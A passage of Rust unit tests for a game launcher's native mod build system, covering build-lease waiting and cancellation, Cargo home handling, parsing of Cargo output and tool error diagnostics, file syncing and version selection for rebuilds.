        assert_ne!(error, cache_error(crate::native_cache::Error::Busy));
        assert!(error.contains("No native mod is turned on"), "{error}");
    }

    /// #19294: a build started while a cache cleanup, Settings → Storage or another launcher's
    /// build holds the build lease says it waits, and builds once the lease is let go.
    #[test]
    fn a_build_waits_for_a_held_lease_then_builds() {
        let _guard = scratch_state();
        let original = backend::Settings::load();
        backend::Settings::load().allow_native_mods().unwrap();
        let (release, released) = std::sync::mpsc::channel::<()>();
        let (held, holding) = std::sync::mpsc::channel();
        let cleanup = std::thread::spawn(move || {
            let _lease = crate::native_cache::Cache::acquire(&backend::build_dir()).unwrap();
            held.send(()).unwrap();
            // Bounded: a build that never waits must fail this test, not hang it.
            let _ = released.recv_timeout(std::time::Duration::from_secs(30));
        });
        holding.recv().unwrap();
        let steps = std::cell::RefCell::new(Vec::new());
        let result = build_then(
            "v0.0.0-not-installed",
            // Runs only once the build has the lease.
            || -> Result<PathBuf, String> {
                steps.borrow_mut().push("staged".to_string());
                Err("staged".into())
            },
            false,
            &instances::selected(),
            None,
            Asked {
                caller: Caller::Window,
                back_up: BackUp::Ask,
                diagnostics: Diagnostics::default(),
            },
            |step| {
                if matches!(step, Step::Busy) {
                    release.send(()).unwrap();
                }
                steps.borrow_mut().push(step.label());
            },
            |_| false,
            None,
            |result| result,
        );
        cleanup.join().unwrap();
        original.save().unwrap();
        assert!(
            matches!(&result, Err(Failed::Other(error)) if error == "staged"),
            "{:?}",
            result.map_err(String::from)
        );
        assert_eq!(*steps.borrow(), [Step::Busy.label(), "staged".to_string()]);
    }

    /// #19294: Stop ends a build's wait for a held build lease, and nothing of the build runs.
    #[test]
    fn stop_ends_a_builds_wait_for_a_held_lease() {
        let _guard = scratch_state();
        let original = backend::Settings::load();
        backend::Settings::load().allow_native_mods().unwrap();
        let held = crate::native_cache::Cache::acquire(&backend::build_dir()).unwrap();
        let steps = std::cell::RefCell::new(Vec::new());
        let result = build_then(
            "v0.0.0-not-installed",
            || -> Result<PathBuf, String> { panic!("staged while the lease was held") },
            false,
            &instances::selected(),
            None,
            Asked {
                caller: Caller::Window,
                back_up: BackUp::Ask,
                diagnostics: Diagnostics::default(),
            },
            |step| {
                if matches!(step, Step::Busy) {
                    cancel();
                }
                steps.borrow_mut().push(step.label());
            },
            |_| false,
            None,
            |result| result,
        );
        drop(held);
        CANCEL.store(false, Ordering::Relaxed);
        original.save().unwrap();
        assert!(
            matches!(&result, Err(Failed::Other(error)) if error == CANCELLED),
            "{:?}",
            result.map_err(String::from)
        );
        assert_eq!(*steps.borrow(), [Step::Busy.label()]);
    }

    /// #19294: the command line's build of an instance's installed mods, queued behind a held
    /// lease, stages them only once it has the lease: the shared staging folder the holder builds
    /// from stays as it is while this one waits.
    #[test]
    fn a_queued_build_of_the_installed_mods_stages_them_only_once_it_has_the_lease() {
        let _guard = scratch_state();
        let original = backend::Settings::load();
        backend::Settings::load().allow_native_mods().unwrap();
        let incoming = installed_incoming();
        fs::create_dir_all(&incoming).unwrap();
        let sentinel = incoming.join("the-running-build-reads-this");
        fs::write(&sentinel, b"kept").unwrap();
        let held = crate::native_cache::Cache::acquire(&backend::build_dir()).unwrap();
        let kept_while_waiting = std::cell::Cell::new(false);
        let result = build_installed(
            "v0.0.0-not-installed",
            &instances::selected(),
            None,
            Asked {
                caller: Caller::CommandLine,
                back_up: BackUp::Ask,
                diagnostics: Diagnostics::default(),
            },
            |step| {
                if matches!(step, Step::Busy) {
                    kept_while_waiting.set(sentinel.is_file());
                    cancel();
                }
            },
            |_| false,
        );
        drop(held);
        CANCEL.store(false, Ordering::Relaxed);
        original.save().unwrap();
        let kept = fs::read(&sentinel);
        let _ = fs::remove_dir_all(&incoming);
        assert!(kept_while_waiting.get());
        assert_eq!(kept.unwrap(), b"kept");
        assert!(
            matches!(&result, Err(Failed::Other(error)) if error == CANCELLED),
            "{:?}",
            result.map_err(String::from)
        );
    }

    /// #19294: native mods turned off while a server export waits for a held lease end the
    /// export once it has the lease, before anything is exported.
    #[test]
    fn a_server_export_checks_consent_again_once_it_has_the_lease() {
        let _guard = scratch_state();
        let original = backend::Settings::load();
        backend::Settings::load().allow_native_mods().unwrap();
        let (release, released) = std::sync::mpsc::channel::<()>();
        let (held, holding) = std::sync::mpsc::channel();
        let holder = std::thread::spawn(move || {
            let _lease = crate::native_cache::Cache::acquire(&backend::build_dir()).unwrap();
            held.send(()).unwrap();
            let _ = released.recv_timeout(std::time::Duration::from_secs(30));
        });
        holding.recv().unwrap();
        let scratch = dir("server-consent");
        let output = scratch.join("server");
        let result = build_server(
            "v0.0.0-not-installed",
            &scratch,
            &output,
            None,
            ServerExport::default(),
            |step| {
                if matches!(step, Step::Busy) {
                    let mut settings = backend::Settings::load();
                    settings.native_mods_allowed_at = None;
                    settings.save().unwrap();
                    release.send(()).unwrap();
                }
            },
            |_| false,
        );
        holder.join().unwrap();
        original.save().unwrap();
        let exported = output.exists();
        let _ = fs::remove_dir_all(scratch);
        assert!(!exported);
        let expected = String::from(Failed::NoConsent);
        assert!(
            matches!(&result, Err(Failed::Other(error)) if *error == expected),
            "{:?}",
            result.map_err(String::from)
        );
    }

    /// #19294: Stop pressed while a build waits, just before the holder lets the lease go, still
    /// ends the build before it stages anything.
    #[test]
    fn stop_as_the_lease_is_let_go_still_ends_the_build() {
        let _guard = scratch_state();
        let original = backend::Settings::load();
        backend::Settings::load().allow_native_mods().unwrap();
        let (waiting, waits) = std::sync::mpsc::channel::<()>();
        let (held, holding) = std::sync::mpsc::channel();
        let holder = std::thread::spawn(move || {
            let lease = crate::native_cache::Cache::acquire(&backend::build_dir()).unwrap();
            held.send(()).unwrap();
            if waits
                .recv_timeout(std::time::Duration::from_secs(30))
                .is_ok()
            {
                // Inside the build's 100 ms pause between tries: Stop, then the lease goes.
                std::thread::sleep(std::time::Duration::from_millis(30));
                cancel();
                drop(lease);
            }
        });
        holding.recv().unwrap();
        let result = build_then(
            "v0.0.0-not-installed",
            || -> Result<PathBuf, String> { panic!("staged after Stop") },
            false,
            &instances::selected(),
            None,
            Asked {
                caller: Caller::Window,
                back_up: BackUp::Ask,
                diagnostics: Diagnostics::default(),
            },
            |step| {
                if matches!(step, Step::Busy) {
                    waiting.send(()).unwrap();
                }
            },
            |_| false,
            None,
            |result| result,
        );
        holder.join().unwrap();
        CANCEL.store(false, Ordering::Relaxed);
        original.save().unwrap();
        assert!(
            matches!(&result, Err(Failed::Other(error)) if error == CANCELLED),
            "{:?}",
            result.map_err(String::from)
        );
    }

    /// #16702: a build whose Cargo runs in the moved Cargo home holds that home for as long as its
    /// lease and every share of it last, so another build folder's cleanup can't claim it; a build
    /// whose build folder keeps its own Cargo home takes nothing outside its lease.
    #[test]
    fn a_build_holds_the_moved_cargo_home_for_as_long_as_its_lease() {
        // The moved home is this process's one scratch folder: one test at a time uses it.
        let _guard = scratch_state();
        let claim = |home: &Path| crate::rust_toolchain::claim_moved_cargo_home(home).map(drop);
        let scratch = tempfile::tempdir().unwrap();
        let lease = |name: &str| {
            let cache = crate::native_cache::Cache::acquire(&scratch.path().join(name)).unwrap();
            holding_cargo_home(cache, &|_| {}).unwrap().unwrap()
        };
        let Some(home) = crate::rust_toolchain::moved_cargo_home() else {
            return; // The Cargo home moves on Windows only.
        };
        struct Cleanup(PathBuf);
        impl Drop for Cleanup {
            fn drop(&mut self) {
                let _ = fs::remove_dir_all(&self.0);
            }
        }
        let _cleanup = Cleanup(home.parent().unwrap().to_path_buf());
        {
            let _ntfs = crate::rust_toolchain::TimesTaken::answer(true);
            let _build = lease("ntfs");
            claim(&home).expect("nothing is held outside the lease");
        }
        let _fat = crate::rust_toolchain::TimesTaken::answer(false);
        let build = lease("fat");
        let shared = build.share().unwrap();
        assert!(matches!(
            claim(&home),
            Err(crate::native_cache::Error::Busy)
        ));
        drop(build);
        assert!(
            matches!(claim(&home), Err(crate::native_cache::Error::Busy)),
            "a share of the lease holds it too"
        );
        drop(shared);
        claim(&home).unwrap();
    }

    /// CocofireHD's review of #16806: the old-build cleanup runs under the build's lease and trims
    /// through a share of it (`Storage::after_build`). With the build's own hold still on the moved
    /// Cargo home, it could never claim that home. The build lets go first, so the cleanup can;
    /// a build of another build folder still keeps it.
    #[test]
    fn the_cleanup_after_a_build_can_claim_the_moved_cargo_home_the_build_used() {
        let _guard = scratch_state();
        let claim = |home: &Path| crate::rust_toolchain::claim_moved_cargo_home(home).map(drop);
        let scratch = tempfile::tempdir().unwrap();
        let lease = |name: &str| {
            let cache = crate::native_cache::Cache::acquire(&scratch.path().join(name)).unwrap();
            holding_cargo_home(cache, &|_| {}).unwrap().unwrap()
        };
        let Some(home) = crate::rust_toolchain::moved_cargo_home() else {
            return; // The Cargo home moves on Windows only.
        };
        struct Cleanup(PathBuf);
        impl Drop for Cleanup {
            fn drop(&mut self) {
                let _ = fs::remove_dir_all(&self.0);
            }
        }
        let _cleanup = Cleanup(home.parent().unwrap().to_path_buf());
        let _fat = crate::rust_toolchain::TimesTaken::answer(false);
        for another_build in [false, true] {
            let other = another_build.then(|| lease("other"));
            let claimed = std::cell::Cell::new(None);
            let returned = logged_then(
                String::clone,
                Ok(lease("this")),
                |cache| {
                    assert!(cache.is_ok());
                    // While it builds, its hold keeps every cleanup out.
                    assert!(matches!(
                        claim(&home),
                        Err(crate::native_cache::Error::Busy)
                    ));
                    Ok::<_, String>(())
                },
                |result| result,
                |cache| {
                    let trim = cache.share().unwrap();
                    claimed.set(Some(claim(&home).is_ok()));
                    drop(trim);
                },
            );
            assert_eq!(returned, Ok(()));
            assert_eq!(
                claimed.get(),
                Some(!another_build),
                "another build: {another_build}"
            );
            drop(other);
        }
    }

    /// #18669: the command line's build of the installed mods whose lease can't be taken (not
    /// busy) still warns of the old-format mods it leaves out, before the lease failure.
    #[test]
    fn a_failed_lease_still_warns_of_old_format_installed_mods() {
        let _guard = scratch_state();
        let original = backend::Settings::load();
        backend::Settings::load().allow_native_mods().unwrap();
        let home = dir("legacy-lease-home");
        fs::create_dir_all(home.join(INSTALLED)).unwrap();
        write_legacy_hmod(&home.join(INSTALLED).join("fps_counter.hmod"));
        let instance = Instance {
            home: home.clone(),
            ..instances::selected()
        };
        // A folder where the lease file should be: the lease fails, not as busy.
        struct Folder(PathBuf);
        impl Drop for Folder {
            fn drop(&mut self) {
                let _ = fs::remove_dir_all(&self.0);
            }
        }
        let lock = Folder(backend::build_dir().join("native/.build.lock"));
        let _ = fs::remove_file(&lock.0);
        fs::create_dir_all(&lock.0).unwrap();
        let result = build(
            "v0.0.0-not-installed",
            &installed_incoming(),
            &instance,
            None,
            Asked {
                caller: Caller::CommandLine,
                back_up: BackUp::Ask,
                diagnostics: Diagnostics::default(),
            },
            |_| {},
            |_| false,
        );
        drop(lock);
        original.save().unwrap();
        let log = fs::read_to_string(log_path()).unwrap();
        let error = String::from(result.unwrap_err());
        assert_ne!(error, cache_error(crate::native_cache::Error::Busy));
        let warned = log.find("fps_counter.hmod").expect(&log);
        let failed = log.find("The build failed:").expect(&log);
        assert!(warned < failed, "{log}");
        let _ = fs::remove_dir_all(home);
    }

    /// #18669: a build that panics still gives the window a result, with the panic in the log;
    /// one that panics after handing its result on gives no second one.
    #[test]
    fn a_panicking_build_still_delivers_one_result() {
        let _guard = scratch_state();
        clear_log().unwrap();
        let got = std::cell::RefCell::new(Vec::new());
        deliver_once::<String>(
            |_| panic!("the build broke"),
            |result| got.borrow_mut().push(result),
        );
        assert!(
            matches!(got.borrow().as_slice(), [Err(Failed::Other(_))]),
            "{:?}",
            got.borrow().iter().map(|r| r.is_ok()).collect::<Vec<_>>()
        );
        let log = fs::read_to_string(log_path()).unwrap();
        assert!(log.contains("Internal error: the build broke"), "{log}");

        got.borrow_mut().clear();
        deliver_once(
            |deliver| {
                deliver(Ok("built".to_string()));
                panic!("the cleanup broke");
            },
            |result| got.borrow_mut().push(result),
        );
        assert!(
            matches!(got.borrow().as_slice(), [Ok(version)] if version == "built"),
            "{:?}",
            got.borrow().iter().map(|r| r.is_ok()).collect::<Vec<_>>()
        );
    }

    /// The build's result is written before the cache cleanup (#18469), so it is the build's
    /// last line: only the cleanup's own notes (what it freed, what it kept) may follow it.
    fn assert_result_then_cleanup(log: &str, result: &str) {
        let lines: Vec<&str> = log.lines().collect();
        let Some(at) = lines.iter().rposition(|l| *l == result) else {
            panic!("no `{result}` line: {log}");
        };
        assert!(
            lines[at + 1..]
                .iter()
                .all(|l| l.starts_with("warning: ") || l.starts_with("Freed ")),
            "only cleanup notes may follow `{result}`: {log}"
        );
    }

    #[test]
    fn cargos_output_gives_the_crate_and_the_progress() {
        assert_eq!(
            parse_cargo("   Compiling serde v1.0.228"),
            vec![Cargo::Compiling("serde".into())]
        );
        assert_eq!(
            parse_cargo("   Building [==>        ] 12/430: serde, syn"),
            vec![Cargo::Progress(12, 430)]
        );
        // The bar is redrawn with carriage returns and escapes, then the next line follows.
        assert_eq!(
            parse_cargo(
                "   Building [=>   ] 3/9: a\r\x1b[K   Building [==>  ] 4/9: b\r      \r   Compiling b v0.1.0"
            ),
            vec![
                Cargo::Progress(3, 9),
                Cargo::Progress(4, 9),
                Cargo::Compiling("b".into())
            ]
        );
        assert!(parse_cargo("warning: unused variable").is_empty());
        assert!(parse_cargo("    Finished `fast` profile in 1m").is_empty());
        // The log leaves out the progress bar, never what follows it on the same line.
        assert_eq!(log_text("   Building [=>   ] 3/9: a"), None);
        assert_eq!(log_text("\x1b[K"), None);
        assert_eq!(
            log_text("   Building [=>   ] 3/9: a\r   Compiling b v1").as_deref(),
            Some("   Compiling b v1")
        );
        assert_eq!(
            log_text("   Building [=>   ] 3/9: a\r\x1b[Kerror[E0425]: cannot find `x`").as_deref(),
            Some("error[E0425]: cannot find `x`")
        );
        assert_eq!(
            log_text("\x1b[K\x1b[33mwarning\x1b[0m: unused").as_deref(),
            Some("warning: unused")
        );
        assert_eq!(log_text("warning: x").as_deref(), Some("warning: x"));
    }

    #[test]
    fn only_changed_files_are_written_again() {
        let (from, to) = (dir("sync-from"), dir("sync-to"));
        fs::create_dir_all(from.join("src")).unwrap();
        fs::write(from.join("src/a.rs"), "a").unwrap();
        fs::write(from.join("src/b.rs"), "b2").unwrap();
        fs::create_dir_all(to.join("src")).unwrap();
        fs::write(to.join("src/a.rs"), "a").unwrap();
        fs::write(to.join("src/b.rs"), "b").unwrap();
        fs::write(to.join("gone.rs"), "x").unwrap();
        let before = fs::metadata(to.join("src/a.rs"))
            .unwrap()
            .modified()
            .unwrap();
        std::thread::sleep(std::time::Duration::from_millis(20));
        sync(&from, &to).unwrap();
        assert_eq!(
            fs::metadata(to.join("src/a.rs"))
                .unwrap()
                .modified()
                .unwrap(),
            before
        );
        assert_eq!(fs::read_to_string(to.join("src/b.rs")).unwrap(), "b2");
        assert!(!to.join("gone.rs").exists());
    }

    /// #10421: a Nightly's source carries its commit's time, older than a build made since on
    /// another Nightly. Its changed files must reach the stage newer than that build, or Cargo
    /// keeps the old crate.
    #[test]
    fn a_changed_file_is_newer_than_the_last_build_even_from_an_older_source() {
        use std::time::{Duration, SystemTime};
        let (from, to) = (dir("sync-old-from"), dir("sync-old-to"));
        let commit = SystemTime::UNIX_EPOCH + Duration::from_secs(1_000_000_000);
        fs::create_dir_all(from.join("crates/horizon-core/src")).unwrap();
        let file = from.join("crates/horizon-core/src/storage.rs");
        fs::write(&file, "pub fn unpack_into() {}").unwrap();
        fs::File::options()
            .write(true)
            .open(&file)
            .unwrap()
            .set_modified(commit)
            .unwrap();
        fs::create_dir_all(to.join("crates/horizon-core/src")).unwrap();
        fs::write(
            to.join("crates/horizon-core/src/storage.rs"),
            "pub fn unpack() {}",
        )
        .unwrap();
        // The older Nightly's build: Cargo records when it started.
        let built = SystemTime::now();
        std::thread::sleep(Duration::from_millis(20));
        sync(&from, &to).unwrap();
        let staged = to.join("crates/horizon-core/src/storage.rs");
        assert_eq!(
            fs::read_to_string(&staged).unwrap(),
            "pub fn unpack_into() {}"
        );
        assert!(fs::metadata(&staged).unwrap().modified().unwrap() > built);
        // A file new to the stage too.
        fs::remove_dir_all(&to).unwrap();
        sync(&from, &to).unwrap();
        assert!(fs::metadata(&staged).unwrap().modified().unwrap() > built);
        fs::remove_dir_all(from).unwrap();
        fs::remove_dir_all(to).unwrap();
    }

    /// levzzz5154's decision (2026-10-29): a rebuild stays on the Horizon the instance plays;
    /// only an update (`--update`, `base_for`'s `update`) moves it to a newer one.
    #[test]
    fn a_rebuild_stays_on_the_instances_horizon_until_an_update() {
        let installed: Vec<String> = [
            "nightly-2026-10-29-4baa571",
            "v2026.10.20",
            "native-83f15fa-0123456789ab",
            "v2026.10.13",
        ]
        .map(String::from)
        .to_vec();
        let base = |current: Option<&str>, update| base_for(current, &installed, update);
        let native = "native-83f15fa-0123456789ab";
        assert_eq!(base(Some(native), false).as_deref(), Some(native));
        assert_eq!(
            base(Some("v2026.10.13"), false).as_deref(),
            Some("v2026.10.13")
        );
        let newest = Some("nightly-2026-10-29-4baa571");
        assert_eq!(base(Some(native), true).as_deref(), newest);
        assert_eq!(base(None, false).as_deref(), newest);
        assert_eq!(base(Some("native-gone"), false).as_deref(), newest);
        assert_eq!(base_for(Some(native), &[native.into()], true), None);
        // Update offers the newest release or Nightly, when newer than the build's own.
        assert_eq!(newer_than("v2026.10.20", &installed).as_deref(), newest);
        assert_eq!(newer_than("nightly-2026-10-29-4baa571", &installed), None);
        let releases = ["v2026.10.20".to_string(), "v2026.10.13".to_string()];
        assert_eq!(newer_than("v2026.10.20", &releases), None);
        assert_eq!(
            newer_than("v2026.10.13", &releases).as_deref(),
            Some("v2026.10.20")
        );
    }

    #[test]
    fn tool_errors_read_in_one_line() {
        let err = "{\n  \"code\": \"E_REVISION\",\n  \"message\": \"requires exact Horizon revision a\",\n  \"file\": \"m.toml\"\n}";
        assert_eq!(
            diagnostic(err).as_deref(),
            Some("E_REVISION: requires exact Horizon revision a (m.toml)")
        );
    }

    #[test]
    fn a_tool_error_starts_with_the_mod_that_does_not_apply() {
        // horizon-mixins e8cd0aa on Horizon 998b1d8 with fast_items 0.1.0 and appleskin 1.0.0
        // (made for ba6344a), as a player's build was on 2026-11-04.
        let err = r#"{
  "code": "E_TARGET_NOT_FOUND",
  "message": "no source function 'horizon_client::game::titles::Game<'_>::draw_titles'",
  "file": "/home/p/.local/share/horizon-launcher/native/mixins.incoming/appleskin/horizon-mixin.toml",
  "mod_id": "appleskin",
  "injection_id": "hud",
  "target": "horizon_client::game::titles::Game<'_>::draw_titles"
}"#;
        let line = diagnostic(err).unwrap();
        assert!(
            line.starts_with("appleskin (hud): E_TARGET_NOT_FOUND: no source function"),
            "{line}"
        );
        // About a whole mod, no injection in it.
        let err = r#"{"code": "E_REVISION", "message": "pinned to a", "mod_id": "chop"}"#;
        assert_eq!(
            diagnostic(err).as_deref(),
            Some("chop: E_REVISION: pinned to a")
        );
    }

    #[test]
    fn a_tool_error_without_mod_id_extracts_culprit_from_file_path() {
        // horizon-mixins e8cd0aa emits E_MODULE_CONFLICT without mod_id (issue #9391).
        let err = r#"{
  "code": "E_MODULE_CONFLICT",
  "message": "conflict in module horizon_physics",
  "file": "/home/p/.local/share/horizon-launcher/native/mixins.incoming/horizon_physics/horizon-mixin.toml"
}"#;
        let line = diagnostic(err).unwrap();
        assert!(
            line.starts_with(
                "horizon_physics: E_MODULE_CONFLICT: conflict in module horizon_physics"
            ),
            "{line}"
        );

        // Windows path with backslashes
        let err_win = r#"{
  "code": "E_MODULE_CONFLICT",
  "message": "conflict in module biomecompass",
  "file": "C:\\Users\\p\\AppData\\Local\\horizon-launcher\\native\\mixins.incoming\\biomecompass\\horizon-mixin.toml"
}"#;
        let line_win = diagnostic(err_win).unwrap();
        assert!(
            line_win
                .starts_with("biomecompass: E_MODULE_CONFLICT: conflict in module biomecompass"),
            "{line_win}"
        );

        // mods.incoming path
        let err_mods = r#"{
  "code": "E_MODULE_CONFLICT",
  "message": "conflict in module worldedit",
  "file": "/home/p/.local/share/horizon-launcher/native/mods.incoming/worldedit/horizon-mod.toml"
}"#;
        let line_mods = diagnostic(err_mods).unwrap();
        assert!(
            line_mods.starts_with("worldedit: E_MODULE_CONFLICT: conflict in module worldedit"),
            "{line_mods}"
        );
    }

    #[test]
    fn a_mods_own_compile_failure_is_traced_to_that_mod() {
        let ids = ["greeter".to_owned(), "fast-ore".to_owned()];
        let error = failure(
            &compiling_mod("fast-ore"),
            "exit status: 101",
            &["error[E0425]: cannot find value `speed`\n --> src/lib.rs:4:9".into()],
            &[],
        );
        assert_eq!(compile_failed_mod(&error, &ids), Some(&ids[1]));
        let game = failure("Compiling the game", "exit status: 101", &[], &[]);
        assert_eq!(compile_failed_mod(&game, &ids), None);
    }

    #[test]
    fn a_failed_build_names_the_crate_its_output_pushed_out() {
        // cargo's output on Linux without ALSA's development files (Rust 1.99.1, 2026-10-31):
        // the build script's report fills the last lines.
        let errors = ["error: failed to run custom build command for `alsa-sys v0.3.1`".to_owned()];
        let tail: Vec<String> = [
            "  The system library `alsa` required by crate `alsa-sys` was not found.",
            "  HINT: you may need to install a package such as alsa, alsa-dev or alsa-devel.",
            "warning: build failed, waiting for other jobs to finish...",
        ]
        .map(str::to_owned)
        .into();
        let e = failure("Compiling the game", "exit status: 101", &errors, &tail);
        assert!(e.starts_with("Compiling the game failed (exit status: 101). Its first errors"));
        assert!(
            e.ends_with(&format!("{}\n…\n{}", errors[0], tail.join("\n"))),
            "{e}"
        );
        // An error still among the last lines isn't said twice.
        let e = failure("horizon-mixins", "exit status: 1", &errors, &errors);
        assert!(e.contains("The end of its output") && e.matches("alsa-sys").count() == 1);
    }

    /// Smart App Control refusing a build script (#5911): cargo names the crate, Windows' reason
    /// is only in a `Caused by` line in the middle of its output, so the error leads with what to do.
    #[cfg(unix)]
    #[test]
    fn a_build_smart_app_control_blocked_says_how_to_build() {
        let _guard = scratch_state();
        clear_log().unwrap();
        // cargo's output on Windows 11 25H2 with Smart App Control on (the report in #5911).
        let mut cmd = Command::new("sh");
        cmd.args(["-c", r#"
            echo 'error: failed to run custom build command for `quote v1.0.47`' >&2
            echo 'Caused by:' >&2
            echo '  could not execute process `C:\target\build-script-build` (never executed)' >&2
            echo 'Caused by:' >&2
            echo '  An Application Control policy has blocked this file. (os error 4551)' >&2
            for i in 1 2 3 4 5 6 7 8 9 10 11 12 13; do echo "warning: build failed, waiting ($i)" >&2; done
            exit 101
        "#]);
        let e = run(cmd, "Building horizon-mixins", |_| {}).unwrap_err();
        assert!(e.starts_with(&rust_toolchain::smart_app_control()), "{e}");
        assert!(e.contains("quote v1.0.47"), "{e}");
        // Another failure says nothing about it.
        let mut cmd = Command::new("sh");
        cmd.args([
            "-c",
            "echo 'error: could not compile `horizon-client`' >&2; exit 101",
        ]);
        let e = run(cmd, "Compiling the game", |_| {}).unwrap_err();
        assert!(!e.contains("Smart App Control"), "{e}");
    }

    #[cfg(unix)]
    #[test]
    fn stop_releases_build_lease_with_term_ignoring_pipe_holder() {
        let _guard = scratch_state();
        clear_log().unwrap();
        arm_cancel();
        let lease = crate::native_cache::Cache::acquire(&backend::build_dir()).unwrap();
        let mut cmd = Command::new("sh");
        // Both pipes stay open after the shell dies. Bound even the old runner's failure.
        cmd.args(["-c", "(trap '' TERM; echo ready >&2; exec sleep 6) & wait"]);
        let started = std::time::Instant::now();
        let result = run_checked_streaming(
            cmd,
            "Compiling demo",
            false,
            |line| {
                if line == "ready" {
                    cancel();
                }
            },
            |mut stdout| {
                let _ = std::io::copy(&mut stdout, &mut std::io::sink());
            },
        );
        arm_cancel();
        drop(lease);
        assert_eq!(result.unwrap_err().error, CANCELLED);
        assert!(started.elapsed() < std::time::Duration::from_secs(4));
        let _next = crate::native_cache::Cache::acquire(&backend::build_dir()).unwrap();
    }

    /// A command that succeeds leaves its time in the build log; one that fails leaves none.
    #[cfg(unix)]
    #[test]
    #[ignore = "daily"]
    fn each_command_logs_its_time() {
        let _guard = scratch_state();
        clear_log().unwrap();
        // Its stdout, which goes to the log, does not end its line.
        let mut cmd = Command::new("sh");
        cmd.args(["-c", "printf output; sleep 0.05"]);
        run(cmd, "Linking the game", |_| {}).unwrap();
        let mut cmd = Command::new("sh");
        cmd.args(["-c", "exit 1"]);
        run(cmd, "Compiling fnr_alpha", |_| {}).unwrap_err();
        let log = fs::read_to_string(log_path()).unwrap();
        let ms: u64 = log
            .lines()
            .find_map(|line| line.strip_prefix("Linking the game: ")?.strip_suffix(" ms"))
            .unwrap_or_else(|| panic!("no timing line in {log}"))
            .parse()
            .unwrap();
        assert!(ms >= 50, "{log}");
        assert!(log.lines().any(|line| line == "output"), "{log}");
        assert!(!log.contains("Compiling fnr_alpha: "), "{log}");
    }

    #[cfg(unix)]
    #[test]
    fn verbose_mirror_streams_filtered_lines_without_changing_failure_tail() {
        let _guard = scratch_state();
        clear_log().unwrap();
        let script = r#"
            printf '   Building [=>   ] 1/2: demo\n' >&2
            printf '\033[K\033[33mwarning\033[0m: unused item\n' >&2
            printf 'error[E0425]: cannot find value `x`\n' >&2
            for i in 1 2 3 4 5 6 7 8 9 10 11 12 13; do printf "note: tail line %d\n" "$i" >&2; done
            exit 101
        "#;
        let mut quiet_cmd = Command::new("sh");
        quiet_cmd.args(["-c", script]);
        let quiet_err = run_checked_inner(
            quiet_cmd,
            "Compiling demo",
            |_| {},
            |_| {},
            None::<fn(pipe::Reader)>,
        )
        .unwrap_err();
        let quiet_log = fs::read_to_string(log_path()).unwrap();

        clear_log().unwrap();
        let mut verbose_cmd = Command::new("sh");
        verbose_cmd.args(["-c", script]);
        let mut mirrored = Vec::new();
        let verbose_err = run_checked_inner(
            verbose_cmd,
            "Compiling demo",
            |_| {},
            |kept| mirrored.push(kept.to_owned()),
            None::<fn(pipe::Reader)>,
        )
        .unwrap_err();
        let verbose_log = fs::read_to_string(log_path()).unwrap();

        assert_eq!(verbose_err.error, quiet_err.error);
        assert_eq!(verbose_log, quiet_log);
        assert!(!mirrored.iter().any(|line| line.contains("Building [=>")));
        assert_eq!(mirrored[0], "warning: unused item");
        assert_eq!(mirrored[1], "error[E0425]: cannot find value `x`");
        assert_eq!(
            mirrored.last().map(String::as_str),
            Some("note: tail line 13")
        );
    }

    #[test]
    fn timings_step_labels_report_path_or_no_cargo() {
        let report = PathBuf::from("/tmp/target/cargo-timings/cargo-timing.html");
        assert_eq!(
            Step::Timings(Some(report.clone())).label(),
            format!("Cargo timings: {}", report.display())
        );
        assert_eq!(
            Step::Timings(None).label(),
            "Cargo timings: no Cargo build ran."
        );
    }
}

#[cfg(test)]
mod registry_binary_tests {
    #[test]
    fn source_preparation_lookup_requires_exact_build_and_target() {
        let index = horizon_platform::mod_package::index::Index::parse(include_str!(
            "../../crates/horizon-mod-package/tests/index/index-v1.json"
        ))
        .unwrap();
        let mut version = index.project("coords_hud").unwrap().versions[0].clone();
        version.native_binaries = vec![horizon_platform::mod_package::index::NativeBinary {
            build: "exact-build".into(),
            target: "aarch64-apple-darwin".into(),
            file: version.file.clone(),
        }];
        assert_eq!(
            version
                .native_binary("exact-build", "aarch64-apple-darwin")
                .unwrap()
                .file
                .name,
            "coords_hud-0.1.0.hmod"
        );
        assert!(version
            .native_binary("other-build", "aarch64-apple-darwin")
            .is_err());
        assert!(version
            .native_binary("exact-build", "x86_64-apple-darwin")
            .is_err());
        version.native_binaries.clear();
        assert!(version
            .native_binary("exact-build", "aarch64-apple-darwin")
            .is_err());
    }
}

#[cfg(all(test, unix))]
#[path = "native_mods/tests/runtime_leases.rs"]
mod runtime_leases_tests;
